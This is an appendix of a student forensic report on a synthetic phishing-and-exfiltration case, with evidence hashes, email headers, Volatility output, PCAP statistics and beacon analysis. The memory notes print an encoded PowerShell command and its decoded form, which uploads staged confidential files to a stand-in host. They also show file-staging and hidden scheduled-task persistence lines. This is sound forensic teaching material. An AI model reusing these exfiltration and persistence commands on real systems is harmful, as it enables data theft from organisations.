EV-02,Task1_Evidence_Sample.txt,Available in supplied archive/repository,3328,1a7782c4976c7eb47509d26ad332cf06,32fa2d8537d2a1479fc0d25c5a9d4bd2601d961a1750e76144e0296efab293d5,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt,Contained in supplied assessment archive,Not stated in archive,"md5sum, sha256sum; HashMyFiles v2.52 GUI/CSV export on Windows runner",work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task1_Evidence_Sample.txt,Working-copy hashes compared with source
EV-03,Task2_Case_Description.pdf,Available in supplied archive/repository,122065,294577c1e5444cc9e3c08ff0a24bed43,f0d65215c3cceecf32039883f7eb5637c029edfc768ae4a6ff359d027913b7da,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task2_Case_Description.pdf,Contained in supplied assessment archive,Not stated in archive,Read-only PDF text extraction for scope review,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task2_Case_Description.pdf,Source case description
EV-04,Task3_Network_Capture.pcapng,Available in supplied archive/repository,5573152,d792031fe05ac0940716369d9d1e5765,6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng,Contained in supplied assessment archive,Not stated in archive,Wireshark/TShark read-only examination,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng,128-byte snap length; TLS payload remains encrypted
EV-05,Task3_Workstation_Image.dd,Available in supplied archive/repository,33554432,ccd2c69180c6ce5057b3ef4d3b7bdf08,86642653e7260df019e0f137d665398f888e597a23ce8e54a2a3bd18918a9ed3,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd,Contained in supplied assessment archive,Not stated in archive,Sleuth Kit and Autopsy 4.23.1,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd,Reduced 32 MiB teaching image; not the full NVMe
EV-06,Task3_Phish_Alert.eml,Available in supplied archive/repository,3216,40f87eed7c07df139e552451c4bfdb05,b6f3bacc118d948b8270f50db8ac357087feb0ed75534b136279164bf72bbc47,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml,Contained in supplied assessment archive,Not stated in archive,Thunderbird offline review and MIME/header parsing,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Phish_Alert.eml,Decoded HTML attachment separately SHA-256 hashed
EV-07,Task3_MemoryDump_Notes.txt,Available in supplied archive/repository,11494,b41fdf8531309fd00f7fe5c1729e9c93,bbf0d24339b900926df53e5c2eb7fd0acec3ae1cc79fe1d9cb283e864028426e,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_MemoryDump_Notes.txt,Contained in supplied assessment archive,Not stated in archive,Read-only review and cross-correlation,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_MemoryDump_Notes.txt,Examiner notes; not a raw memory image
EV-08,Task3_Volatility3_Triage_Output.txt,Available in supplied archive/repository,3489,4ac6e5b5e416bb42d7a48f370dbdd259,ff96ce990fc86fe5b593cfc1051e982061c99aadbb31bcff83a7dae536db1e16,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Volatility3_Triage_Output.txt,Contained in supplied assessment archive,Not stated in archive,Review of supplied Volatility 3 examiner export,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Volatility3_Triage_Output.txt,Raw 8 GiB memory image is not supplied; no fresh raw-image Volatility run claimed
EV-09,Task4_Incident_Log_St Marys.txt,Available in supplied archive/repository,10195,d8cc89465600fee0c69d02e28a4bfece,44cbf33fcb090e0e91b265161cd8599dadbd971cdd176c71d13781b6d07afcbe,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task4_Incident_Log_St Marys.txt,Contained in supplied assessment archive,Not stated in archive,Read-only review and timeline correlation,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task4_Incident_Log_St Marys.txt,Source timestamps retained and normalised to BST in report
EV-10,Appendix_D_Forensic_Timeline_Master_Reference.txt,Available in supplied archive/repository,4071,dd604cd321eff703bea11f550706c4b9,f275591288ef1dc48408815f11a21b08c54a7412f81817a948a4bf0af7c46d85,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_D_Forensic_Timeline_Master_Reference.txt,Contained in supplied assessment archive,Not stated in archive,Chronology cross-check,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_D_Forensic_Timeline_Master_Reference.txt,"Contextual anchor source, not a complete timeline"
EV-11,Appendix_E_Analyst_Summary_Sheet.txt,Available in supplied archive/repository,5000,3cd7e3fb8cffa51196062292557a06c8,a67c26d2deeba6a7a03e7a456fdc39bc6ba0a2ebb96bd8443eb8f1faf1d12248,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_E_Analyst_Summary_Sheet.txt,Contained in supplied assessment archive,Not stated in archive,IOC and known-good/uncertain candidate cross-check,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Appendix_E_Analyst_Summary_Sheet.txt,Triage support; indicators independently validated
EV-12,Task5_Forensic_Report_Template.docx,Available in supplied archive/repository,41255,a16d87cf8f12d97b14031c4206abcb5a,b0616c9fca76e18cf6fec0b673a15d5c4a59e5ed28b1e55bfe64be1347dc7425,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task5_Forensic_Report_Template.docx,Contained in supplied assessment archive,Not stated in archive,Used as report style/template source,work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task5_Forensic_Report_Template.docx,Template body cleaned before report generation; styles retained
EV-13,Supplementary evidence support pack archive,Available in supplied archive/repository,328550,b993209cda346a5bd1fc44b3444f8c5f,b833d8567343776675a5bea5a8e298d06d6ca4d94c2d23a0edf8ada5469b8f9e,data/CPS6004_Evidence_Support_Pack.zip,Student-supplied reference archive,Not stated in archive,Archive hash only; reference material cross-checked,data/CPS6004_Evidence_Support_Pack.zip,Parser illustrations are not labelled as application screenshots
EV-14,WS-LPATEL_20260917.mem (original memory image),Referenced only — raw image not supplied,8589934592,Not available,4ebc7bf2cdf2cb5ba194a9f79bbd7f5486d5018c701497189c28eef69408baf3,SHA-256 and size reported in supplied Volatility 3 triage export,Reported acquisition completion: 17 Sep 2026 10:05:51 BST,IR-COLLECT; post-copy verification recorded by IR-ANALYST,Supplied examiner triage export and memory notes only,Not supplied,"Incident log records a post-copy SHA-256 match; raw memory bytes are not supplied here for independent re-hashing, and no fresh Volatility 3 run is claimed"
EV-15,WS-LPATEL_NVMe.E01 (full workstation image),Referenced only — E01 image not supplied,Not available,Not available,3fd1dd018c62c57a13861bf9463f401e6e6ae9b58fdb682c78ff498d23d66a31,SHA-256 reported in supplied incident log,17 Sep 2026 10:28:11–11:41:22 BST; hardware write blocker Tableau-T356789,IR-COLLECT; verification recorded by IR-ANALYST,Not examined as a file; only the separate reduced teaching image was examined,Not supplied,SHA-256 is transcribed from the incident log; E01 bytes are not supplied here for independent re-hashing

~~~

## Appendix B. Selected forensic outputs


**Email header and attachment analysis**

~~~text
From: Aaron Mills - GreenGrid Procurement <aaron.mills@greengrid-energy.co.uk>
Return-Path: <notifications@greengrid-docs.example>
Reply-To: tenderdesk@greengrid-docs.example
To: Leena Patel <lpatel@stmarysrenewables.co.uk>
Subject: RE: North Sea Array - tender clarification and revised cable schedule
Date: Thu, 17 Sep 2026 08:44:41 +0100
Message-ID: <RNL-4821-170926@greengrid-docs.example>
Authentication-Results: MAIL-GW1.stmarysrenewables.internal;    spf=pass smtp.mailfrom=greengrid-docs.example;    dkim=pass header.d=greengrid-docs.example header.s=s1;    dmarc=fail (p=reject) header.from=greengrid-energy.co.uk

Attachment: Tender_Clarification_17Sep.html
Content-Type: text/html
Decoded bytes: 512
SHA256: ac4d5f2498cbf96f1f140873b8cedc8446a75047bcfed8c05ad19cc344300bf9

~~~

**Supplied Volatility 3 triage export**

~~~text
CPS6004 - Volatility 3 Triage Export (Synthetic)
Case: INC-2026-441 | Host: WS-LPATEL
Source memory acquisition: WS-LPATEL_20260917.mem (8,589,934,592 bytes)
Acquisition completed: 17 Sep 2026 10:05:51 BST
SHA256: 4ebc7bf2cdf2cb5ba194a9f79bbd7f5486d5018c701497189c28eef69408baf3

IMPORTANT: This is a supplied examiner triage export generated from the original memory acquisition.
The full 8 GB memory image is not included in the student archive. Treat this output as one evidence source and correlate it with Task3_MemoryDump_Notes.txt and other artefacts.

[windows.pslist.PsList]
PID    PPID   ImageFileName       Threads  Handles  Session  CreateTime (BST)        ExitTime
884    760    explorer.exe        62       2140     1        2026-09-17 08:11:42     -
4020   884    OUTLOOK.EXE         48       1611     1        2026-09-17 08:12:09     -
5208   4020   msedge.exe          37       1012     1        2026-09-17 08:47:52     -
6124   884    powershell.exe      0        -        1        2026-09-17 08:50:18     2026-09-17 09:38:17
7884   6124   7z.exe              0        -        1        2026-09-17 09:09:12     2026-09-17 09:11:34
6760   884    OneDrive.exe        31       902      1        2026-09-17 08:11:51     -

[windows.cmdline.CmdLine]
PID  Process          Args
5208 msedge.exe       "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --single-argument file:///C:/Users/lpatel/AppData/Local/Microsoft/Windows/INetCache/Content.Outlook/.../Tender_Clarification_17Sep.html
6124 powershell.exe   powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <redacted-for-training>
7884 7z.exe           7z.exe a -tzip C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip C:\Users\lpatel\AppData\Local\Temp\NSAE_work\*
6760 OneDrive.exe     "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background

[windows.netscan.NetScan]
Offset             Proto  LocalAddr      LocalPort ForeignAddr      ForeignPort State        PID   Owner
0x9f010010         TCPv4  10.24.17.57    53409     203.0.113.44     443         CLOSED       6124  powershell.exe
0x9f010190         TCPv4  10.24.17.57    54111     192.0.2.145      443         CLOSED       6124  powershell.exe
0x9f011200         TCPv4  10.24.17.57    51122     192.0.2.40       443         ESTABLISHED  6760  OneDrive.exe
0x9f011a90         TCPv4  10.24.17.57    49721     192.0.2.30       443         CLOSED       5208  msedge.exe

[windows.filescan.FileScan - selected]
0x7e1101a0  \Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip
0x7e114bc0  \Users\lpatel\AppData\Roaming\sync.ps1
0x7e118800  \Users\lpatel\Downloads\Tender_Clarification_Viewer.zip
0x7e11c2a0  \Windows\System32\Tasks\Microsoft\Windows\Update\TelemetrySync
0x7e11d840  \Users\lpatel\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\OneDrive.lnk

[windows.registry.printkey.PrintKey - selected]
Hive Offset  Key                                                      Last Write (BST)
0xb9012000   HKCU\Software\Microsoft\Windows\CurrentVersion\Run    2026-09-01 11:04:33
Values:
  OneDrive = "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background
Note: no TelemetrySync value observed in Run key. Scheduled-task persistence should be assessed separately.

[Analyst caveat]
Memory capture occurred after PID 6124 was terminated and after EDR quarantined sync.ps1 and deleted the TelemetrySync scheduled task. Absence from a live list is therefore not evidence that the artefact never existed.

~~~

**Memory examiner notes**

~~~text
VOLATILITY3 / EDR MEMORY TRIAGE NOTES - SYNTHETIC TRAINING ARTEFACT
Case ID: SMR-FOR26-0917
Host: WS-LPATEL
User: SMR\lpatel (lpatel@stmarysrenewables.co.uk)
Memory image: WS-LPATEL_20260917.mem
Capture completed: 17 Sep 2026 10:05:51 BST (09:05:51 UTC)
Endpoint artefact timestamps in this file are BST (UTC+1) unless explicitly marked.

IMPORTANT CONTEXT
- The suspicious PowerShell process had been terminated by EDR before memory acquisition.
- These notes combine surviving memory structures, EDR live-response output cached in memory, command-history remnants and selected strings.
- Absence of a process from the final pslist output does not prove that it did not execute earlier.

[1] PROCESS LIST - windows.pslist / correlated EDR cache
PID   PPID  Start (BST)   Process               Image / Notes
4     0     boot          System                C:\Windows\System32\ntoskrnl.exe
676   4     07:56:03      smss.exe              C:\Windows\System32\smss.exe
812   764   07:56:07      csrss.exe             C:\Windows\System32\csrss.exe
924   764   07:56:08      wininit.exe            C:\Windows\System32\wininit.exe
1012  924   07:56:09      services.exe           C:\Windows\System32\services.exe
1056  924   07:56:09      lsass.exe              C:\Windows\System32\lsass.exe
1440  1012  07:56:12      svchost.exe            C:\Windows\System32\svchost.exe
2208  1012  08:03:44      explorer.exe           C:\Windows\explorer.exe
3496  2208  08:07:11      OneDrive.exe           C:\Program Files\Microsoft OneDrive\OneDrive.exe
4116  2208  08:09:32      OUTLOOK.EXE            C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE
4680  4116  08:47:52      msedge.exe             C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
4728  4680  08:47:53      msedge.exe             Renderer child
4860  4680  08:47:54      msedge.exe             Network service child
5392  2208  08:10:28      Teams.exe              C:\Users\lpatel\AppData\Local\Microsoft\Teams\current\Teams.exe
6124  2208  08:50:22      powershell.exe         TERMINATED by EDR at 09:38:17 BST; record recovered from EDR cache
6212  6124  08:50:23      conhost.exe            TERMINATED; stale process object fragment
6880  6124  09:09:12      7z.exe                 TERMINATED; command line recovered
7044  1012  08:12:01      SearchIndexer.exe      C:\Windows\System32\SearchIndexer.exe
7356  1012  08:18:46      MsMpEng.exe            Microsoft Defender
8120  1012  08:35:05      WmiPrvSE.exe           C:\Windows\System32\wbem\WmiPrvSE.exe
8424  2208  08:41:19      notepad.exe            C:\Windows\System32\notepad.exe

[2] PROCESS TREE / PARENT-CHILD CORRELATION
OUTLOOK.EXE (4116)
  -> msedge.exe (4680) at 08:47:52 BST
explorer.exe (2208)
  -> powershell.exe (6124) at 08:50:22 BST  [EDR cached record]
       -> conhost.exe (6212)
       -> 7z.exe (6880) at 09:09:12 BST

Analyst caution: explorer.exe as parent does not identify which user action launched PowerShell. Correlate with browser/download artefacts.

[3] SELECTED COMMAND LINES - windows.cmdline / EDR cache
3496 OneDrive.exe /background
4680 msedge.exe --single-argument C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.lnk
6124 powershell.exe -NoLogo -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand JABjAD0AJwBoAHQAdABwAHMAOgAvAC8AdABlAGwAZQBtAGUAdAByAHkALQBzAHkAbgBjAC4AZQB4AGEAbQBwAGwAZQAvAGEAcABpAC8AdgAyAC8AYwBoAGUAYwBrACcAOwAKACQAegA9ACIAJABlAG4AdgA6AEwATwBDAEEATABBAFAAUABEAEEAVABBAFwAVABlAG0AcABcAFMATQBSAF8AVABlAG4AZABlAHIAXwAyADAAMgA2AC0AMAA5AC0AMQA3AC4AegBpAHAAIgA7AAoAJAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AdgBhAHUAbAB0AHMAaABhAHIAZQAtAGYAaQBsAGUAcwAuAGUAeABhAG0AcABsAGUALwB1AHAAbABvAGEAZAAvAHMAZQBzAHMAaQBvAG4ALwA0AGQAOABjADIAJwA7AAoAUwB0AGEAcgB0AC0AUwBsAGUAZQBwACAALQBTAGUAYwBvAG4AZABzACAANAA1ADsACgBJAG4AdgBvAGsAZQAtAFcAZQBiAFIAZQBxAHUAZQBzAHQAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACAALQBVAHIAaQAgACQAYwAgAHwAIABPAHUAdAAtAE4AdQBsAGwAOwAKAGkAZgAoAFQAZQBzAHQALQBQAGEAdABoACAAJAB6ACkAewBJAG4AdgBvAGsAZQAtAFIAZQBzAHQATQBlAHQAaABvAGQAIAAtAFUAcgBpACAAJAB1ACAALQBNAGUAdABoAG8AZAAgAFAAdQB0ACAALQBJAG4ARgBpAGwAZQAgACQAegAgAC0AQwBvAG4AdABlAG4AdABUAHkAcABlACAAJwBhAHAAcABsAGkAYwBhAHQAaQBvAG4ALwBvAGMAdABlAHQALQBzAHQAcgBlAGEAbQAnAH0A
6880 7z.exe a -tzip "C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip" "C:\Users\lpatel\AppData\Local\Temp\NSAE_work\*"
8424 notepad.exe C:\Users\lpatel\Documents\meeting-notes.txt

[4] DECODED POWERSHELL FRAGMENT - recovered from ScriptBlock cache
$c='https://telemetry-sync.example/api/v2/check';
$z="$env:LOCALAPPDATA\Temp\SMR_Tender_2026-09-17.zip";
$u='https://vaultshare-files.example/upload/session/4d8c2';
Start-Sleep -Seconds 45;
Invoke-WebRequest -UseBasicParsing -Uri $c | Out-Null;
if(Test-Path $z){Invoke-RestMethod -Uri $u -Method Put -InFile $z -ContentType 'application/octet-stream'}

Additional recovered fragments:
- Copy-Item "\\FILES-SRV1\NorthSea\Tender\NSAE_Tender_Pricing_v7.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Engineering\WTG_Cable_Route_RevC.dwg" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\PMO\Risk_Register_Internal.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Tender\Bid_Strategy_Notes.docx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Copy-Item "\\FILES-SRV1\NorthSea\Commercial\Supplier_Discount_Schedule.xlsx" "$env:LOCALAPPDATA\Temp\NSAE_work\"
- Remove-Item "$env:LOCALAPPDATA\Temp\NSAE_work" -Recurse -Force   [command fragment only; execution not independently confirmed]

[5] NETWORK CONNECTIONS - windows.netscan / cached socket records
PID    Local endpoint             Remote endpoint              State / Notes
4680   10.24.16.57:53301              198.51.100.77:443            CLOSED - secure-greengrid.example
6124   10.24.16.57:53312              203.0.113.44:443             CLOSED - telemetry-sync.example
6124   10.24.16.57:53405              203.0.113.44:443             CLOSED - repeated short TLS sessions
6124   10.24.17.57:53408               203.0.113.44:443             CLOSED - record cached after wired isolation
6124   10.24.16.57:53701              192.0.2.145:443              CLOSED - vaultshare-files.example
6124   10.24.16.57:53722              192.0.2.145:443              CLOSED - second TLS session / resume candidate
3496   10.24.16.57:53019              192.0.2.40:443               ESTABLISHED - corporate SharePoint/OneDrive service
5392   10.24.16.57:53101              192.0.2.30:443               ESTABLISHED - Teams CDN

[6] FILE / HANDLE ARTEFACTS - windows.filescan + EDR cache
- C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.zip
- C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.lnk
- C:\Users\lpatel\AppData\Roaming\sync.ps1
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\NSAE_Tender_Pricing_v7.xlsx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\WTG_Cable_Route_RevC.dwg
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Risk_Register_Internal.xlsx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Bid_Strategy_Notes.docx
- C:\Users\lpatel\AppData\Local\Temp\NSAE_work\Supplier_Discount_Schedule.xlsx
- C:\Users\lpatel\AppData\Local\Temp\SMR_Tender_2026-09-17.zip

Archive metadata recovered from memory:
  name=SMR_Tender_2026-09-17.zip
  size=48,371,944 bytes
  sha256=88b0f6d88be6e264f741728d8f0c60c3d0b581d3d50f5f9eaf2a2fa0a6c31f24
  central-directory strings include five confidential filenames and one public PDF.

[7] PERSISTENCE / CONFIGURATION ARTEFACTS
A. Scheduled Task cache fragment:
   Path: \Microsoft\Windows\Update\TelemetrySync
   Action: powershell.exe -NoProfile -WindowStyle Hidden -File C:\Users\lpatel\AppData\Roaming\sync.ps1
   Trigger: At logon of SMR\lpatel + repeat every 15 minutes for 4 hours
   Created: 17 Sep 2026 08:54:11 BST
   Status at capture: task object not present in live scheduler; EDR cache records deletion at 09:40:09 BST

B. Registry Run entry (likely legitimate / compare before classifying):
   HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive
   Value: "C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background
   LastWrite: 04 Aug 2026 11:20:42 BST

C. Registry MRU / RecentDocs:
   Tender_Clarification_Viewer.zip
   Tender_Clarification_Viewer.lnk
   SMR_Tender_2026-09-17.zip

[8] BROWSER / EMAIL STRINGS
- file:///C:/Users/lpatel/AppData/Local/Microsoft/Windows/INetCache/Content.Outlook/.../Tender_Clarification_17Sep.html
- https://secure-greengrid.example/review?ref=RNL-4821
- https://secure-greengrid.example/d/Tender_Clarification_Viewer.zip
- referrer=attachment://Tender_Clarification_17Sep.html
- page-title="GreenGrid Secure Tender Review"
- downloaded-file="C:\Users\lpatel\Downloads\Tender_Clarification_Viewer.zip"
- SmartScreen reputation: unknown / first-seen

[9] TOKEN / SESSION STRINGS (SYNTHETIC - REDACT IN STUDENT REPORTS)
- X-Upload-Session: 4d8c2-7f21-b9aa
- Authorization: Bearer eyJ0cmFpbmluZyI6InN5bnRoZXRpYyJ9.<REDACTED>
- Cookie: VSSESSID=training-redacted-value
Analyst note: Tokens can be evidentially relevant but should not be reproduced unnecessarily in a report.

[10] MALFIND / SUSPICIOUS MEMORY REGIONS
- powershell.exe PID 6124: no live VAD available at capture because process terminated.
- msedge.exe PID 4680: normal executable/private regions; no direct injected-code finding in selected scan.
- WmiPrvSE.exe PID 8120: one RWX region flagged heuristically; hash maps to signed EDR sensor plugin in allow-list cache.
Analyst caution: a heuristic hit is not equivalent to malicious injection.

[11] TIMELINE FRAGMENTS (BST)
08:47:52 - Outlook-associated HTML attachment opened; Edge launched.
08:48:03 - Browser established TLS to secure-greengrid.example.
08:49:11 - Tender_Clarification_Viewer.zip downloaded.
08:50:22 - Suspicious powershell.exe started (EDR cached record).
08:54:11 - TelemetrySync scheduled task created.
08:55-09:04 - Several confidential files read from FILES-SRV1.
09:09:12 - 7z.exe started to create SMR_Tender_2026-09-17.zip.
09:11:33 - Archive creation recorded by EDR.
09:13:17 - First large TLS upload flow to vaultshare-files.example (network source uses UTC 08:13:17).
09:20:05 - DLP high-severity alert generated (network source uses UTC 08:20:05).
09:31:02 - Wired switch port quarantined.
09:32:25 - Wi-Fi lease renewed for the same workstation.
09:38:17 - powershell.exe terminated by EDR operator.
09:39:02 - sync.ps1 quarantined by EDR.
09:40:09 - scheduled task removed by automated remediation.
09:47:30 - EDR full network containment applied.
10:02:14 - Memory acquisition started.
10:05:51 - Memory acquisition completed.

[12] ANALYST QUESTIONS / CAUTIONS
- Which network sessions are best supported as C2, and which are routine business traffic?
- Does the available evidence prove that the 48,371,944-byte archive was completely exfiltrated? State the strongest defensible conclusion and limitations.
- Separate the suspicious TelemetrySync task from legitimate startup artefacts.
- Account for the UTC/BST difference when building a consolidated timeline.
- Consider how process termination, file quarantine and scheduled-task deletion before memory/disk acquisition affect evidential completeness.

Suggested Volatility3 starting points:
  windows.pslist
  windows.pstree
  windows.cmdline
  windows.netscan
  windows.filescan
  windows.registry.hivelist
  windows.registry.printkey
  windows.malfind

Training notice: This is a synthetic artefact; no live credentials, malware or external systems are present.

~~~

**PCAP capture metadata**

~~~text
File name:           /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Network_Capture.pcapng
File type:           Wireshark/... - pcapng
File encapsulation:  Ethernet
File timestamp precision:  microseconds (6)
Packet size limit:   file hdr: (not set)
Packet size limit:   inferred: 128 bytes
Number of packets:   34 k
File size:           5573 kB
Data size:           52 MB
Capture duration:    4195.090000 seconds
First packet time:   2026-09-17 07:36:12.000000
Last packet time:    2026-09-17 08:46:07.090000
Data byte rate:      12 kBps
Data bit rate:       100 kbps
Average packet size: 1510.07 bytes
Average packet rate: 8 packets/s
SHA256:              6a02dac05ee12a1421cb9c4e57432892ba9613f2ba508214e15bc00a8bd43cca
SHA1:                5cec76f52da84326ac5c4709087e79dfc80b967b
Strict time order:   True
Number of interfaces in file: 1
Interface #0 info:
                     Encapsulation = Ethernet (1 - ether)
                     Capture length = 128
                     Time precision = microseconds (6)
                     Time ticks per second = 1000000
                     Number of stat entries = 0
                     Number of packets = 34857

~~~

**Protocol hierarchy**

~~~text

===================================================================
Protocol Hierarchy Statistics
Filter: 

eth                                      frames:34857 bytes:52636489
  ip                                     frames:34857 bytes:52636489
    udp                                  frames:14 bytes:1288
      dns                                frames:14 bytes:1288
    tcp                                  frames:34843 bytes:52635201
      http                               frames:6 bytes:1003
        _ws.short                        frames:5 bytes:793
        data-text-lines                  frames:1 bytes:210
          _ws.short                      frames:1 bytes:210
      tls                                frames:34788 bytes:52631552
        _ws.short                        frames:34788 bytes:52631552
===================================================================

~~~

**TCP conversations**

~~~text
================================================================================
TCP Conversations
Filter:<No Filter>
                                                           |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                                           | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
10.24.16.57:53701          <-> 192.0.2.145:443                  1 54 bytes    22268 33 MB       22269 33 MB      2225.000000000       225.0000
10.24.16.57:53722          <-> 192.0.2.145:443                  1 54 bytes    11061 16 MB       11062 16 MB      2466.000000000       109.0000
10.24.17.57:54111          <-> 192.0.2.145:443                  1 54 bytes     1440 2174 kB      1441 2174 kB    3479.000000000        33.0000
10.24.16.57:53210          <-> 198.51.100.77:80                 2 264 bytes       3 256 bytes       5 520 bytes   715.000000000         0.0800
10.24.16.57:53211          <-> 198.51.100.77:80                 2 195 bytes       3 328 bytes       5 523 bytes   752.000000000         0.0800
10.24.16.57:53212          <-> 198.51.100.77:80                 2 201 bytes       3 245 bytes       5 446 bytes   779.000000000         0.0800
10.24.16.57:53312          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes   892.000000000         0.0900
10.24.16.57:53400          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1194.000000000         0.0900
10.24.16.57:53401          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1490.000000000         0.0900
10.24.16.57:53402          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  1797.000000000         0.0900
10.24.16.57:53403          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2093.000000000         0.0900
10.24.16.57:53404          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2399.000000000         0.0900
10.24.16.57:53405          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2694.000000000         0.0900
10.24.60.19:55001          <-> 198.51.100.199:443               2 328 bytes       2 328 bytes       4 656 bytes  2698.000000000         0.0900
10.24.16.57:53888          <-> 198.51.100.201:443               2 328 bytes       2 328 bytes       4 656 bytes  2726.000000000         0.0900
10.24.16.57:53406          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  2996.000000000         0.0900
10.24.16.57:53407          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3297.000000000         0.0900
10.24.17.57:53408          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3592.000000000         0.0900
10.24.17.57:53409          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  3900.000000000         0.0900
10.24.17.57:53410          <-> 203.0.113.44:443                 2 328 bytes       2 328 bytes       4 656 bytes  4195.000000000         0.0900
================================================================================

~~~

**Upload flow summary**

~~~text
tcp_stream,source_ip,destination_ip,first_packet_utc,last_packet_utc,tcp_payload_bytes,payload_packets
8,10.24.16.57,192.0.2.145,2026-09-17T08:13:17.010105+00:00,2026-09-17T08:17:01.989895+00:00,32505856,22265
10,10.24.16.57,192.0.2.145,2026-09-17T08:17:18.009856+00:00,2026-09-17T08:19:06.990144+00:00,16143832,11058
16,10.24.17.57,192.0.2.145,2026-09-17T08:34:11.022949+00:00,2026-09-17T08:34:43.977051+00:00,2097152,1437

~~~

**Beacon interval analysis**

~~~text
Unique initial TCP SYN streams to 203.0.113.44: 12
01 2026-09-17T07:51:04+00:00 10.24.16.57 -> 203.0.113.44
02 2026-09-17T07:56:06+00:00 10.24.16.57 -> 203.0.113.44
03 2026-09-17T08:01:02+00:00 10.24.16.57 -> 203.0.113.44
04 2026-09-17T08:06:09+00:00 10.24.16.57 -> 203.0.113.44
05 2026-09-17T08:11:05+00:00 10.24.16.57 -> 203.0.113.44
06 2026-09-17T08:16:11+00:00 10.24.16.57 -> 203.0.113.44
07 2026-09-17T08:21:06+00:00 10.24.16.57 -> 203.0.113.44
08 2026-09-17T08:26:08+00:00 10.24.16.57 -> 203.0.113.44
09 2026-09-17T08:31:09+00:00 10.24.16.57 -> 203.0.113.44
10 2026-09-17T08:36:04+00:00 10.24.17.57 -> 203.0.113.44
11 2026-09-17T08:41:12+00:00 10.24.17.57 -> 203.0.113.44
12 2026-09-17T08:46:07+00:00 10.24.17.57 -> 203.0.113.44
Intervals seconds: 302.0, 296.0, 307.0, 296.0, 306.0, 295.0, 302.0, 301.0, 295.0, 308.0, 295.0
Mean interval seconds: 300.27
Range seconds: 295.0-308.0

~~~

**Disk partition layout**

~~~text
DOS Partition Table
Offset Sector: 0
Units are in 512-byte sectors

      Slot      Start        End          Length       Description
000:  Meta      0000000000   0000000000   0000000001   Primary Table (#0)
001:  -------   0000000000   0000002047   0000002048   Unallocated
002:  000:000   0000002048   0000065535   0000063488   Win95 FAT16 (0x0e)

~~~

**Disk filesystem metadata**

~~~text
FILE SYSTEM INFORMATION
--------------------------------------------
File System Type: FAT16

OEM Name: MSWIN4.1
Volume ID: 0x26091744
Volume Label (Boot Sector): SMR_EVID26 
Volume Label (Root Directory): SMR_EVID26 
File System Type Label: FAT16   

Sectors before file system: 2048

File System Layout (in sectors)
Total Range: 0 - 63487
* Reserved: 0 - 0
** Boot Sector: 0
* FAT 0: 1 - 62
